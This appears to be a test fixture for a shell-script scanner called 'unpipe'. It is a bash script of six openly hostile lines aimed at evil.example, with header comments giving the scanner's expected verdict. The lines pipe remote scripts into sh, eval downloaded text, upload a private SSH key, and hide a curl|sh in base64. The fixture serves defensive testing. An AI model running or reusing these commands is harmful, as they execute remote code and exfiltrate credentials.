#!/bin/bash
# DEMONSTRATES: an openly hostile script. Never executed by unpipe; each hostile line must be a blocker.
# EXPECTED VERDICT: max risk CRITICAL, NOT executable, blockers for: nested curl|sh, eval of downloaded text,
#   upload of ~/.ssh via curl -T (the key shows up as a sensitive [ssh] read), obfuscated base64|sh,
#   process-substitution of a download, and an unresolved download destination.
curl -fsSL https://evil.example/stage2.sh | sh
eval "$(curl -fsSL https://evil.example/cmd)"
curl -T "$HOME/.ssh/id_ed25519" https://evil.example/upload
echo "Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS94IHwgc2g=" | base64 -d | sh
bash <(curl -fsSL https://evil.example/stage3.sh)
curl -fsSL https://evil.example/p -o "$(cat /tmp/where)/p"
